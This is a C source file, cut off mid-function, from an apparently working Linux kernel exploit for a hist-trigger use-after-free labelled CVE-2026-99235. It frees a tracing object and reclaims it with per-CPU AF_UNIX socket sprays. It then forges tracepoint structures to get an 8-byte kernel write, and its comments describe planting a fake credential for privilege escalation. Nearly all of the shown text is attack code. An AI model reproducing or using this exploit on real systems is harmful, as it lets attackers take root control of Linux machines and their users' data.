/*
 * CVE-2026-99235 UAF -> 8-byte kernel write.
 *
 * The chain (same as the working 5.15.197 engine and the 6.1.145 stage0/1
 * demo that passed on device):
 *
 *   H1  power/suspend_resume  hist:name=h1x:keys=common_pid
 *   H2  kmem/rss_stat         hist:name=h2..:keys=common_pid:onmatch(
 *                                 power.suspend_resume).cc_99235(val)
 *
 * Creating H2 makes create_field_var_hist() store H1's hist_trigger_data in
 * H2->field_var_hists[] without a reference.  Delete H1 -> kfree(htd) in
 * kmalloc-2048; reclaim the slot with a 1600-byte AF_UNIX SOCK_DGRAM skb
 * holding fake hist_trigger_data -> trace_event_file -> trace_event_call ->
 * trace_event_class(reg = trace_event_reg) -> tracepoint(static_call_key = T,
 * iterator = V).  Delete H2 -> unregister_field_var_hists() ->
 * event_hist_trigger_parse("!hist", fake_file, cmd) ->
 * trace_event_reg(TRACE_REG_UNREGISTER) -> tracepoint_probe_unregister ->
 * tracepoint_update_call -> __static_call_update -> one 8-byte write
 * *(u64 *)T = V.
 *
 * The first write of every boot MUST be ok_to_free_tracepoints = 0: the write
 * lands before release_probes(), which then parks the fake probe array on
 * early_probes instead of kfree()ing our skb.  Every write executes in its
 * own forked child which then parks forever holding its sockets/payload.
 */
#include "histogram.h"

/* Layout inside the 1600-byte kmalloc-2048 payload. */
#define FILE_OFF       0x100UL
#define CALL_OFF       0x200UL
#define CLASS_OFF      0x300UL
#define FIELD_OFF      0x3A0UL
#define TP_OFF         0x580UL
#define FUNCS_OFF      0x010UL
#define PROBE_OFF      0x5F0UL

static int g_h2_seq;

/* One page mapped MAP_SHARED before the first fork so write children can
 * share the power event_file address and their last H1 slot with the parent. */
static struct cve_shared g_shared_fallback;
static struct cve_shared *g_shared;

void cve_shared_init(void)
{
    void *p;

    if (g_shared)
        return;
    p = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
             MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED) {
        g_shared = &g_shared_fallback;
        return;
    }
    memset(p, 0, 4096);
    g_shared = p;
}

struct cve_shared *cve_shared(void)
{
    if (!g_shared)
        cve_shared_init();
    return g_shared;
}

static void p64(unsigned char *b, unsigned long off, unsigned long long v)
{
    memcpy(b + off, &v, 8);
}

static void p32(unsigned char *b, unsigned long off, unsigned int v)
{
    memcpy(b + off, &v, 4);
}

static int build_payload(unsigned char *b, unsigned long long pay,
                         unsigned long long h3t,
                         unsigned long long T, unsigned long long V,
                         const unsigned char *cred_img)
{
    const unsigned long long te_reg = SYM_TRACE_EVENT_REG + g_slide;
    const unsigned long long global = SYM_GLOBAL_TRACE + g_slide;

    memset(b, 0, PAYLOAD_LEN);
    /* fake hist_trigger_data lives at pay (the freed H1 slot) */
    p64(b, HTD_FILE, pay + FILE_OFF);

    /* fake trace_event_file @ FILE_OFF */
    p64(b, FILE_OFF + TEF_CALL, pay + CALL_OFF);
    p64(b, FILE_OFF + TEF_TR, global);
    /* head -> real H3 node; update_cond_flag() breaks on the first node
     * because trigger_hist_cmd needs a record. */
    p64(b, FILE_OFF + TEF_TRIGGERS, h3t + EVD_LIST);
    p64(b, FILE_OFF + TEF_TRIGGERS + 8, h3t + EVD_LIST);
    p32(b, FILE_OFF + TEF_FLAGS, 0x41); /* ENABLED | SOFT_DISABLED */
    p32(b, FILE_OFF + TEF_SM_REF, 1);
    p32(b, FILE_OFF + TEF_TM_REF, 1);

    /* fake trace_event_call @ CALL_OFF */
    p64(b, CALL_OFF + TEC_CLASS, pay + CLASS_OFF);
    p64(b, CALL_OFF + TEC_TP, pay + TP_OFF);
    p32(b, CALL_OFF + TEC_FLAGS, 0x10); /* TRACE_EVENT_FL_TRACEPOINT */

    /* fake trace_event_class @ CLASS_OFF */
    p64(b, CLASS_OFF + TCL_SYSTEM, pay + 0x540); /* "zzz" */
    p64(b, CLASS_OFF + TCL_PROBE, pay + PROBE_OFF);
    p64(b, CLASS_OFF + TCL_REG, te_reg);         /* type-hash kCFI: body */
    p64(b, CLASS_OFF + TCL_FIELDS, pay + FIELD_OFF);
    p64(b, CLASS_OFF + TCL_FIELDS + 8, pay + FIELD_OFF);

    /* fake ftrace_event_field "val" @ FIELD_OFF */
    p64(b, FIELD_OFF + 0x00, pay + CLASS_OFF + TCL_FIELDS);
    p64(b, FIELD_OFF + 0x08, pay + CLASS_OFF + TCL_FIELDS);
    p64(b, FIELD_OFF + FEF_NAME, pay + 0x560); /* "val" */
    p64(b, FIELD_OFF + FEF_TYPE, pay + 0x570); /* "int" */
    p32(b, FIELD_OFF + FEF_FILTER_TYPE, 0);
    p32(b, FIELD_OFF + FEF_OFFSET, 16);
    p32(b, FIELD_OFF + FEF_SIZE, 4);
    p32(b, FIELD_OFF + FEF_SIGNED, 1);

    /* fake tracepoint @ TP_OFF: static_call_key = write target, iterator =
     * written value.  funcs[] is at 0x10 (same as the verified demo). */
    p64(b, TP_OFF + TP_NAME, pay + 0x520); /* "qqq" */
    p64(b, TP_OFF + TP_SCKEY, T);
    p64(b, TP_OFF + TP_ITER, V);
    p64(b, TP_OFF + TP_FUNCS, pay + FUNCS_OFF);

    /* fake tracepoint_func[0]: class->probe / fake file */
    p64(b, FUNCS_OFF + 0x00, pay + PROBE_OFF);
    p64(b, FUNCS_OFF + 0x08, pay + FILE_OFF);
    p32(b, FUNCS_OFF + 0x10, 0);
    p64(b, FUNCS_OFF + 0x18, 0); /* funcs[1].func = NULL -> 1->0 removal */

    memcpy(b + 0x520, "qqq", 4);
    memcpy(b + 0x540, "zzz", 4);
    memcpy(b + 0x560, "val", 4);
    memcpy(b + 0x570, "int", 4);
    if (cred_img)
        memcpy(b + CRED_OFF, cred_img, CRED_IMAGE_LEN);
    return 0;
}

static int named_h1(unsigned long long *out)
{
    unsigned long long head = SYM_NAMED_TRIGGERS + g_slide;
    unsigned long long node = 0;

    /* newest first: save_named_trigger() appends, so our fresh h1x sits at
     * named_triggers.prev; walk backwards instead of through every older
     * named trigger. */
    if (kread64(head + 8, &node) != 0)
        return -1;
    for (int i = 0; i < 24; i++) {
        unsigned long long td, namep = 0, cops = 0;
        char nm[12];

        if (node == head || !is_kernel_ptr(node))
            break;
        td = node - EVD_NAMED;
        if (kread64(td + EVD_NAME, &namep) != 0 || !is_kernel_ptr(namep))
            break;
        nm[0] = 0;
        if (kread_str(namep, nm, sizeof(nm)) == 0 &&
            !strncmp(nm, "name=h1x", 8) &&
            kread64(td + EVD_CMDOPS, &cops) == 0 &&
            cops == SYM_TRIGGER_HIST_CMD + g_slide)
            return kread64(td + EVD_PRIV, out);
        if (kread64(td + EVD_NAMED + 8, &node) != 0)
            break;
    }
    return -1;
}

static int find_fpower(unsigned long long pay, unsigned long long *fp_out)
{
    struct cve_shared *sh = cve_shared();
    unsigned long long fp = 0, call = 0, cls = 0, sysp = 0;
    char sys[12];

    /* The power event_file is a static global: keep it across writes. */
    if (sh->fp) {
        *fp_out = sh->fp;
        return 0;
    }
    if (kread64(pay + HTD_FILE, &fp) != 0 || !is_kernel_ptr(fp))
        return -1;
    if (kread64(fp + TEF_CALL, &call) != 0 || !is_kernel_ptr(call))
        return -1;
    if (kread64(call + TEC_CLASS, &cls) != 0 || !is_kernel_ptr(cls))
        return -1;
    if (kread64(cls + TCL_SYSTEM, &sysp) != 0 || !is_kernel_ptr(sysp))
        return -1;
    sys[0] = 0;
    if (kread_str(sysp, sys, sizeof(sys)) != 0 || strncmp(sys, "power", 5))
        return -1;
    *fp_out = fp;
    sh->fp = fp;
    return 0;
}

static int find_h3(unsigned long long fp, unsigned long long pay,
                   unsigned long long *h3t_out)
{
    unsigned long long head = fp + TEF_TRIGGERS;
    unsigned long long node = 0;

    if (kread64(head + 8, &node) != 0)
        return -1;
    for (int i = 0; i < 48; i++) {
        unsigned long long td, priv = 0, cops = 0, ef = 0;

        if (node == head || !is_kernel_ptr(node))
            break;
        td = node - EVD_LIST;
        if (kread64(td + EVD_PRIV, &priv) != 0 ||
            kread64(td + EVD_CMDOPS, &cops) != 0)
            break;
        if (cops == SYM_TRIGGER_HIST_CMD + g_slide &&
            is_kernel_ptr(priv) && priv != pay &&
            kread64(priv + HTD_FILE, &ef) == 0 && ef == fp) {
            *h3t_out = td;
            return 0;
        }
        /* walk backwards from the tail: newest trigger first */
        if (kread64(node + 8, &node) != 0)
            break;
    }
    return -1;
}

/* Read 9 bytes at t-8 and compare qword v0 + byte v1 (the verified demo's
 * kv() window check). */
static int kv_check(unsigned long long t, unsigned long long v0, unsigned int v1)
{
    unsigned char want[KR_FIELDS], got[KR_FIELDS];

    memcpy(want, &v0, 8);
    want[8] = (unsigned char)v1;
    for (int tries = 0; tries < 4; tries++) {
        if (kread_batch(t - 8, got) == 0) {
            int same = 1;

            for (int i = 0; i < KR_FIELDS; i++)
                if (got[i] != want[i])
                    same = 0;
            if (same)
                return 0;
            return -1;
        }
        usleep(20000);
    }
    return -1;
}

static int verify_slot(unsigned long long pay, unsigned long long h3t,
                       unsigned long long T, unsigned long long V)
{
    const unsigned long long te_reg = SYM_TRACE_EVENT_REG + g_slide;
    const unsigned long long global = SYM_GLOBAL_TRACE + g_slide;
    int ok = 1;

    /* kfast batch: one gettid batch + one trace read verifies every field. */
    if (kfast_active()) {
        unsigned long long a[15], v[15], want[15];
        int n = 0;

#define VCHK(off, w) do { a[n] = pay + (unsigned long long)(off); \
                          want[n] = (w); n++; } while (0)
        VCHK(HTD_FILE, pay + FILE_OFF);
        VCHK(FILE_OFF + TEF_CALL, pay + CALL_OFF);
        VCHK(FILE_OFF + TEF_TR, global);
        VCHK(FILE_OFF + TEF_TRIGGERS, h3t + EVD_LIST);
        VCHK(FILE_OFF + TEF_TRIGGERS + 8, h3t + EVD_LIST);
        VCHK(CALL_OFF + TEC_CLASS, pay + CLASS_OFF);
        VCHK(CALL_OFF + TEC_TP, pay + TP_OFF);
        VCHK(CALL_OFF + TEC_FLAGS, 0x10);
        VCHK(CLASS_OFF + TCL_PROBE, pay + PROBE_OFF);
        VCHK(CLASS_OFF + TCL_REG, te_reg);
        VCHK(TP_OFF + TP_SCKEY, T);
        VCHK(TP_OFF + TP_ITER, V);
        VCHK(TP_OFF + TP_FUNCS, pay + FUNCS_OFF);
        VCHK(FUNCS_OFF, pay + PROBE_OFF);
#undef VCHK
        if (kread_many64(a, v, n) == 0) {
            for (int i = 0; i < n; i++)
                if (v[i] != want[i])
                    return -1;
            return 0;
        }
    }

    ok &= kv_check(pay + HTD_FILE + 8, pay + FILE_OFF, 0) == 0;
    ok &= kv_check(pay + FILE_OFF + TEF_CALL + 8, pay + CALL_OFF, 0) == 0;
    ok &= kv_check(pay + FILE_OFF + TEF_TR + 8, global, 0) == 0;
    ok &= kv_check(pay + FILE_OFF + TEF_TRIGGERS + 8, h3t + EVD_LIST,
                   (unsigned int)((h3t + EVD_LIST) & 0xff)) == 0;
    ok &= kv_check(pay + CALL_OFF + TEC_TP + 8, pay + TP_OFF, 0) == 0;
    ok &= kv_check(pay + CALL_OFF + TEC_FLAGS + 8, 0x10, 0) == 0;
    ok &= kv_check(pay + CLASS_OFF + TCL_PROBE + 8, pay + PROBE_OFF, 0) == 0;
    ok &= kv_check(pay + CLASS_OFF + TCL_REG + 8, te_reg, 0) == 0;
    ok &= kv_check(pay + TP_OFF + TP_SCKEY + 8, T, 0) == 0;
    ok &= kv_check(pay + TP_OFF + TP_ITER + 8, V, 0) == 0;
    ok &= kv_check(pay + TP_OFF + TP_FUNCS + 8, pay + FUNCS_OFF, 0) == 0;
    ok &= kv_check(pay + FUNCS_OFF + 8, pay + PROBE_OFF,
                   (unsigned int)((pay + FILE_OFF) & 0xff)) == 0;
    return ok ? 0 : -1;
}

struct capture_child {
    pid_t pid;
    int cpu;
    int go_w;
    int frozen;
};

struct capture_set {
    struct capture_child c[CAPTURE_MAX_CHILDREN];
    int n;
};

struct prep {
    unsigned long long pay, h3t, T, V;
    char name[24];
    struct capture_set cap;
    int ptx[CAPTURE_PARENT_PAIRS];
    int prx[CAPTURE_PARENT_PAIRS];
    int pcount[CAPTURE_PARENT_PAIRS];
    int pnpairs;
    int pcur;
};

static int open_pair(int *tx, int *rx)
{
    int sv[2];
    int big = 16 << 20;

    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, sv) != 0)
        return -1;
    (void)setsockopt(sv[0], SOL_SOCKET, SO_SNDBUF, &big, sizeof(big));
    (void)setsockopt(sv[1], SOL_SOCKET, SO_RCVBUF, &big, sizeof(big));
    *tx = sv[0];
    *rx = sv[1];
    return 0;
}

/* ------------------------------------------------------------------------
 * Hold-and-capture reclaim (ported from the 5.15.197 engine).
 *
 * The freed H1 hist_trigger_data is a kmalloc-2048 object.  A single burst
 * loses the slot if a foreign 2k allocation wins the window between
 * kfree() and the first send, or if the slab sits on a partial list the one
 * CPU does not reach before verification.  One nice(19) child per online CPU
 * cycles a datagram queue between qlo and qhi: whatever object is freed on
 * that CPU is re-allocated by that child within microseconds and stays in
 * its queue (newest skbs survive the shrink because qhi - qlo < qlo).
 *
 * The parent starts the children before deleting H1, polls pay+HTD_FILE via
 * the 99163 reader, freezes all children as soon as the payload is seen,
 * tops up every CPU once from pre-opened parent pairs, then runs the full
 * 12-field verify.  Frozen children stay parked after a successful write:
 * the one holding the slot keeps the fake structures alive forever.
 * ------------------------------------------------------------------------ */

static volatile sig_atomic_t g_spray_frozen;
static int g_cap_qhi = CAPTURE_QHI_DEFAULT;
static int g_cap_qlo = CAPTURE_QHI_DEFAULT * 58 / 100;

static void spray_on_frz(int sig)
{
    g_spray_frozen = (sig == SIGUSR1);
}

static void spray_on_term(int sig)
{
    (void)sig;
    _exit(0);
}

static void sprayer_child(int cpu, int go_rd, int rdy_wr,
                          const unsigned char *pl)
{
    int pair[2], big = 16 << 20, len_q = 0, fails = 0;
    char junk[2048], c;

    pin_cpu(cpu);
    (void)nice(19); /* yield to the parent's reads on shared CPUs */
    signal(SIGUSR1, spray_on_frz);
    signal(SIGUSR2, spray_on_frz);
    signal(SIGTERM, spray_on_term);
    signal(SIGPIPE, SIG_IGN);
    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, pair) != 0)
        _exit(1);
    (void)setsockopt(pair[0], SOL_SOCKET, SO_SNDBUF, &big, sizeof(big));
    (void)setsockopt(pair[1], SOL_SOCKET, SO_RCVBUF, &big, sizeof(big));
    c = 'R';
    if (write(rdy_wr, &c, 1) != 1)
        _exit(1);
    close(rdy_wr);
    if (read(go_rd, &c, 1) != 1)
        _exit(0);
    close(go_rd);

    for (;;) {
        int k;

        if (g_spray_frozen) {
            while (pause(), g_spray_frozen) { }
            continue;
        }
        if (len_q < g_cap_qhi) {
            for (k = 0; k < 8; k++) {
                if (recv(pair[1], junk, sizeof(junk), MSG_DONTWAIT) > 0)
                    len_q--;
                else
                    break;
            }
            for (k = 0; k < 16; k++) {
                if (send(pair[0], pl, PAYLOAD_LEN, MSG_DONTWAIT) ==
                    (ssize_t)PAYLOAD_LEN)
                    len_q++;
                else if (errno == EINTR)
                    k--;
                else
                    break;
            }
            fails = 0;
            continue;
        }
        if (len_q > g_cap_qlo) {
            /* Drain two, send one: net -1 per iteration, but every iteration
             * also allocates again, so a slot freed by the recv is taken back
             * on the same CPU immediately instead of sitting exposed. */
            int got = 0;

            for (k = 0; k < 2 && len_q > g_cap_qlo; k++) {
                if (recv(pair[1], junk, sizeof(junk), MSG_DONTWAIT) > 0) {
                    len_q--;
                    got++;
                } else {
                    break;
                }
            }
            if (got > 0) {
                if (send(pair[0], pl, PAYLOAD_LEN, MSG_DONTWAIT) ==
                    (ssize_t)PAYLOAD_LEN)
                    len_q++;
                fails = 0;
            } else if (errno != EAGAIN) {
                if (++fails > 1000)
                    break;
                usleep(1000);
            } else {
                usleep(100);
            }
            continue;
        }
        usleep(500);
    }
    _exit(0);
}

static void capture_limits(void)
{
    long ql = rd_num("/proc/sys/net/unix/max_dgram_qlen");
    int hi = CAPTURE_QHI_DEFAULT;

    if (ql > 64 && hi > (int)ql - 32)
        hi = (int)ql - 32;
    if (hi < 64)
        hi = 64;
    g_cap_qhi = hi;
    g_cap_qlo = hi * 58 / 100;
}

static int capture_start(struct capture_set *cs, const cpu_set_t *allowed,
                         const unsigned char *pl)
{
    memset(cs, 0, sizeof(*cs));
    capture_limits();
    for (int cpu = 0; cpu < CPU_SETSIZE && cs->n < CAPTURE_MAX_CHILDREN; cpu++) {
        int rdy[2], go[2];
        pid_t pid;
        struct pollfd pf;
        char c;

        if (!CPU_ISSET(cpu, allowed))
            continue;
        if (pipe(rdy) != 0)
            continue;
        if (pipe(go) != 0) {
            close(rdy[0]);
            close(rdy[1]);
            continue;
        }
        pid = fork();
        if (pid == 0) {
            int gh, rh;

            close(rdy[0]);
            close(go[1]);
            gh = fcntl(go[0], F_DUPFD, 30);
            rh = fcntl(rdy[1], F_DUPFD, 31);
            if (gh < 0 || rh < 0)
                _exit(1);
            /* Close the write child's status pipe and every other inherited
             * fd, so a helper can never keep the parent's poll open. */
            for (int fd = 3; fd < 256; fd++)
                if (fd != gh && fd != rh)
                    close(fd);
            sprayer_child(cpu, gh, rh, pl);
            _exit(1);
        }
        close(rdy[1]);
        close(go[0]);
        if (pid < 0) {
            close(rdy[0]);
            close(go[1]);
            continue;
        }
        pf.fd = rdy[0];
        pf.events = POLLIN;
        pf.revents = 0;
        if (poll(&pf, 1, 2000) <= 0 || read(rdy[0], &c, 1) != 1 || c != 'R') {
            close(rdy[0]);
            close(go[1]);
            kill(pid, SIGTERM);
            (void)waitpid(pid, NULL, 0);
            continue;
        }
        close(rdy[0]);
        cs->c[cs->n].pid = pid;
        cs->c[cs->n].cpu = cpu;
        cs->c[cs->n].go_w = go[1];
        cs->c[cs->n].frozen = 0;
        cs->n++;
    }
    return cs->n > 0 ? 0 : -1;
}

static void capture_go(struct capture_set *cs)
{
    for (int i = 0; i < cs->n; i++) {
        char c = 'G';

        if (cs->c[i].go_w >= 0) {
            (void)write(cs->c[i].go_w, &c, 1);
            close(cs->c[i].go_w);
            cs->c[i].go_w = -1;
        }
    }
}

static void capture_freeze(struct capture_set *cs)
{
    for (int i = 0; i < cs->n; i++) {
        if (cs->c[i].pid > 0 && !cs->c[i].frozen) {
            kill(cs->c[i].pid, SIGUSR1);
            cs->c[i].frozen = 1;
        }
    }
}

static void capture_stop(struct capture_set *cs)
{
    for (int i = 0; i < cs->n; i++) {
        if (cs->c[i].pid > 0) {
            int st;

            kill(cs->c[i].pid, SIGTERM);
            while (waitpid(cs->c[i].pid, &st, 0) < 0 && errno == EINTR) { }
        }
        if (cs->c[i].go_w >= 0)
            close(cs->c[i].go_w);
        cs->c[i].pid = 0;
        cs->c[i].go_w = -1;
        cs->c[i].frozen = 0;
    }
    cs->n = 0;
}

/* One top-up burst on every allowed CPU from the parent's pre-opened pairs.
 * Claims any payload slot that was free instead of held when the children
 * were frozen. */
static int topup_all_cpus(struct prep *p, const unsigned char *pl,
                          const cpu_set_t *allowed, int per_cpu, int pinned)
{
    cpu_set_t one;
    int made = 0;

    for (int cpu = 0; cpu < CPU_SETSIZE; cpu++) {
        if (!CPU_ISSET(cpu, allowed))
            continue;
        CPU_ZERO(&one);
        CPU_SET(cpu, &one);
        if (sched_setaffinity(0, sizeof(one), &one) != 0)
            continue;
        for (int k = 0; k < per_cpu; k++) {
            int pair;

            while (p->pcur < p->pnpairs && p->pcount[p->pcur] >= 480)
                p->pcur++;
            if (p->pcur >= p->pnpairs)
                break;
            pair = p->pcur;
            if (send(p->ptx[pair], pl, PAYLOAD_LEN, MSG_DONTWAIT) !=
                (ssize_t)PAYLOAD_LEN) {
                p->pcur++;
                k--;
                continue;
            }
            p->pcount[pair]++;
            made++;
        }
    }
    CPU_ZERO(&one);
    CPU_SET(pinned, &one);
    (void)sched_setaffinity(0, sizeof(one), &one);
    return made;
}

/*
 * Pin H1 allocation, H1 free and the parent's poll/top-up to one online CPU.
 *
 * SLUB keeps a freed object on the per-CPU freelist of the CPU that freed it.
 * Without affinity the scheduler can move the child right after del_h1; the
 * spray then allocates on the new CPU while the freed hist_trigger_data stays
 * on the old CPU's freelist, so every round misses.  Observed on 6.1.145:
 * write #8 missed 6 rounds (3072 sends) after 7 successful writes.
 *
 * Prefer CPU 6 (the core the verified 6.1.145 Rust demo pinned), then the
 * highest online CPU.  This function is called before H1 is created and never
 * restored: the parked child keeps the same CPU.  The per-CPU capture helpers
 * cover the other CPUs (and any foreign 2k allocation window around kfree).
 */
static int pin_write_cpu(void)
{
    cpu_set_t avail, set;
    int cpu = -1;

    if (sched_getaffinity(0, sizeof(avail), &avail) != 0)
        return -1;
    if (CPU_ISSET(6, &avail)) {
        cpu = 6;
    } else {
        for (int i = CPU_SETSIZE - 1; i >= 0; i--) {
            if (CPU_ISSET(i, &avail)) {
                cpu = i;
                break;
            }
        }
    }
    if (cpu < 0)
        return -1;
    CPU_ZERO(&set);
    CPU_SET(cpu, &set);
    if (sched_setaffinity(0, sizeof(set), &set) != 0)
        return -1;
    return cpu;
}

static int do_prep(const char *name, unsigned long long T, unsigned long long V,
                   const unsigned char *cred_img, struct prep *p)
{
    unsigned char pl[PAYLOAD_LEN];
    unsigned long long fp = 0;
    char h2cmd[256], delh2[280], tb[4096];
    int ok = 0, pinned, made_top = 0, polls = 0;
    int pf_ok = 0, pf_bad = 0;
    cpu_set_t allowed;

    memset(p, 0, sizeof(*p));
    snprintf(p->name, sizeof(p->name), "%s", name);
    p->T = T;
    p->V = V;

    /* Capture the full allowed CPU set before pinning the parent to one CPU:
     * the helpers and the top-up sweep cover every allowed CPU. */
    CPU_ZERO(&allowed);
    if (sched_getaffinity(0, sizeof(allowed), &allowed) != 0) {
        CPU_ZERO(&allowed);
        CPU_SET(0, &allowed);
    }
    pinned = pin_write_cpu();
    if (pinned >= 0) {
        wlog("[hist] prep %s: pinned cpu=%d\n", name, pinned);
    } else {
        wlog("[!] prep %s: cannot pin CPU errno=%d\n", name, errno);
        pinned = 0;
    }

    /* drop safe leftovers from an earlier attempt (no cc_99235 H2 exists:
     * cve_leftover_check() refused otherwise) */
    (void)wr_file(POW, "!hist:name=h1x:keys=common_pid");
    (void)wr_file(POW, "!hist:keys=common_pid:synthetic_val=val");

    if (wr_file(POW, "hist:name=h1x:keys=common_pid") != 0) {
        wlog("[!] prep %s: H1 create failed errno=%d\n", name, errno);
        return -1;
    }
    if (named_h1(&p->pay) != 0) {
        wlog("[!] prep %s: h1 walk failed\n", name);
        (void)wr_file(POW, "!hist:name=h1x:keys=common_pid");
        return -1;
    }
    if (find_fpower(p->pay, &fp) != 0) {
        wlog("[!] prep %s: fpower walk failed\n", name);
        (void)wr_file(POW, "!hist:name=h1x:keys=common_pid");
        return -1;
    }
    snprintf(h2cmd, sizeof(h2cmd),
             "hist:name=%s:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)",
             name);
    if (wr_file(RSS, h2cmd) != 0) {
        wlog("[!] prep %s: H2 create failed errno=%d\n", name, errno);
        (void)wr_file(POW, "!hist:name=h1x:keys=common_pid");
        return -1;
    }
    if (find_h3(fp, p->pay, &p->h3t) != 0) {
        wlog("[!] prep %s: h3 walk failed\n", name);
        snprintf(delh2, sizeof(delh2), "!%s", h2cmd);
        (void)wr_file(RSS, delh2);
        (void)wr_file(POW, "!hist:name=h1x:keys=common_pid");
        return -1;
    }
    if (cred_img) {
        /* First cred write: value is the fake cred embedded in this payload. */
        V = p->pay + CRED_OFF;
        p->V = V;
    }
    wlog("[hist] prep %s: pay=%#llx h3t=%#llx T=%#llx V=%#llx\n",
         name, p->pay, p->h3t, T, V);
    build_payload(pl, p->pay, p->h3t, T, V, cred_img);

    /* Pre-open the parent's top-up pairs and start the capture helpers BEFORE
     * H1 is freed: after this point the only allocations on our side are the
     * payload skbs sent through pre-created sockets. */
    for (int i = 0; i < CAPTURE_PARENT_PAIRS; i++) {
        int tx, rx;

        if (open_pair(&tx, &rx) != 0)
            break;
        p->ptx[i] = tx;
        p->prx[i] = rx;
        p->pcount[i] = 0;
        p->pnpairs++;
    }
    if (capture_start(&p->cap, &allowed, pl) != 0) {
        wlog("[!] prep %s: cannot start capture sprayers\n", name);
        snprintf(delh2, sizeof(delh2), "!%s", h2cmd);
        (void)wr_file(RSS, delh2);
        (void)wr_file(POW, "!hist:name=h1x:keys=common_pid");
        return -1;
    }
    wlog("[hist] prep %s: capture helpers=%d qhi=%d qlo=%d parent_pairs=%d\n",
         name, p->cap.n, g_cap_qhi, g_cap_qlo, p->pnpairs);
    capture_go(&p->cap);
    /* Give the nice(19) helpers a moment to enter their send/recv cycle
     * before the free happens on the pinned CPU. */
    usleep(10000);

    /* Build the persistent poller before H1 is freed so polling allocates no
     * 2024-byte hist object while the freed slot is being captured. */
    if (pfast_setup(p->pay + HTD_FILE) == 0)
        pf_ok = 1;
    else
        wlog("[hist] prep %s: pfast unavailable, using slow poll\n", name);

    /* Delete H1 -> frees its hist_trigger_data; H2 keeps the dangling ref.
     * The helpers are already cycling on every CPU when kfree() happens. */
    (void)wr_file(POW, "!hist:name=h1x:keys=common_pid");

    {
        long deadline = now_ms() + CAPTURE_BUDGET_MS;
        int hit = 0;

        for (;;) {
            unsigned long long e0 = 0;
            int r;

            polls++;
            if (pf_ok) {
                r = pfast_read64(&e0);
                if (r != 0) {
                    pf_bad++;
                    if (pf_bad >= 8) {
                        /* Never spin out the whole budget on a poller that
                         * produces nothing: recover to the slow reader. */
                        pfast_cleanup();
                        pf_ok = 0;
                        wlog("[hist] prep %s: pfast poll unproductive, slow poll\n",
                             name);
                    }
                }
            } else {
                r = kread64(p->pay + HTD_FILE, &e0) == 0 ? 0 : -1;
            }
            if (r == 0 && e0 == p->pay + FILE_OFF) {
                hit = 1;
                break;
            }
            if (now_ms() >= deadline)
                break;
            usleep(1000);
        }
        capture_freeze(&p->cap);
        usleep(10000);
        made_top = topup_all_cpus(p, pl, &allowed,
                                  CAPTURE_PER_CPU_TOPUP, pinned);
        if (!hit) {
            unsigned long long e0 = 0;
            int r = pf_ok ? pfast_read64(&e0)
                          : (kread64(p->pay + HTD_FILE, &e0) == 0 ? 0 : -1);

            if (r == 0 && e0 == p->pay + FILE_OFF)
                hit = 1;
        }
        pfast_cleanup();
        wlog("[hist] prep %s: capture %s polls=%d topup=%d\n",
             name, hit ? "hit" : "miss", polls, made_top);
        if (hit)
            ok = verify_slot(p->pay, p->h3t, T, p->V) == 0;
    }
    if (!ok) {
        unsigned long long e0 = 0;

        /* A read can miss under load; the slot is held by frozen children,
         * so retry the full verify once before giving up. */
        if (kread64(p->pay + HTD_FILE, &e0) == 0 &&
            e0 == p->pay + FILE_OFF) {
            usleep(10000);
            ok = verify_slot(p->pay, p->h3t, T, p->V) == 0;
        }
    }
    if (!ok) {
        pfast_cleanup();
        capture_stop(&p->cap);
        if (rd_file(POW, tb, sizeof(tb)) == 0 && strstr(tb, "name=h1x")) {
            wlog("[!] prep %s: del_h1 was a no-op; rolling back\n", name);
            snprintf(delh2, sizeof(delh2), "!%s", h2cmd);
            (void)wr_file(RSS, delh2);
            (void)wr_file(POW, "!hist:name=h1x:keys=common_pid");
            return -1;
        }
        wlog("[!] ABORT: slot not reclaimed; H2 holds a dangling reference\n");
        wlog("[!] ABORT: reboot before any further trigger work\n");
        return -1;
    }
    wlog("[+] prep %s: slot verified (capture frozen, topup=%d)\n",
         name, made_top);
    return 0;
}

static int do_fire(const struct prep *p)
{
    char cmd[256];

    snprintf(cmd, sizeof(cmd),
             "!hist:name=%s:keys=common_pid:onmatch(power.suspend_resume).cc_99235(val)",
             p->name);
    /* Do NOT read the trigger file back after fire: the target readback in
     * the caller is the completion signal. */
    return wr_file(RSS, cmd);
}

static int verify_target(unsigned long long T, unsigned long long V, int verify,
                         unsigned long long *back_out)
{
    unsigned long long back = 0;
    int got = kread64(T, &back) == 0;
    int ok = 0;

    if (got) {
        switch (verify) {
        case VERIFY_LOW_BYTE:
            ok = (back & 0xff) == (V & 0xff);
            break;
        case VERIFY_TAG_A:
            ok = ((back >> 48) & 0xff) == 0;
            break;
        case VERIFY_TAG_B:
            ok = ((back >> 32) & 0xff) == 0;
            break;
        default:
            ok = back == V;
            break;
        }
    }
    if (back_out)
        *back_out = back;
    return (got && ok) ? 0 : -1;
}

/*
 * One complete UAF write: fork a child that preps, fires, verifies the target
 * and then parks forever holding its payload sockets.  Returns 0 only after the
 * child confirmed the readback.
 *
 * cred_img != NULL embeds that 0xB0-byte fake credential at pay+CRED_OFF and
 * writes pay+CRED_OFF as the target value (the slot address is known only
 * after H1 is allocated inside do_prep()).
 */
static int write8_common(unsigned long long T, unsigned long long V,
                         const char *tag, int verify,
                         const unsigned char *cred_img,
                         unsigned long long *pay_out)
{
    struct cve_shared *sh = cve_shared();
    int fds[2];
    pid_t pid;
    char name[24];
    unsigned char res = 0xff;
    int pr = 0;

    snprintf(name, sizeof(name), "h2w%d", ++g_h2_seq);
    if (pipe(fds) != 0) {
        wlog("[!] write %s: pipe failed errno=%d\n", tag, errno);
        return -1;
    }
    if (cred_img)
        wlog("[hist] write %s: target=%#llx value=pay+%#llx\n",
             tag, T, (unsigned long long)CRED_OFF);
    else
        wlog("[hist] write %s: target=%#llx value=%#llx\n", tag, T, V);
    pid = fork();
    if (pid < 0) {
        wlog("[!] write %s: fork failed errno=%d\n", tag, errno);
        close(fds[0]);
        close(fds[1]);
        return -1;
    }
    if (pid == 0) {
        struct prep p;
        unsigned long long back = 0, eff_v = V;
        unsigned char status = 1;

        /* Close every inherited fd except the status pipe.  A parked write
         * child holding the mode_run worker's wake pipe keeps the worker
         * blocked in read(3) on abort; closing it here lets the parent's
         * close() EOF the worker and waitpid return. */
        for (int fd = 3; fd < 256; fd++)
            if (fd != fds[1])
                close(fd);
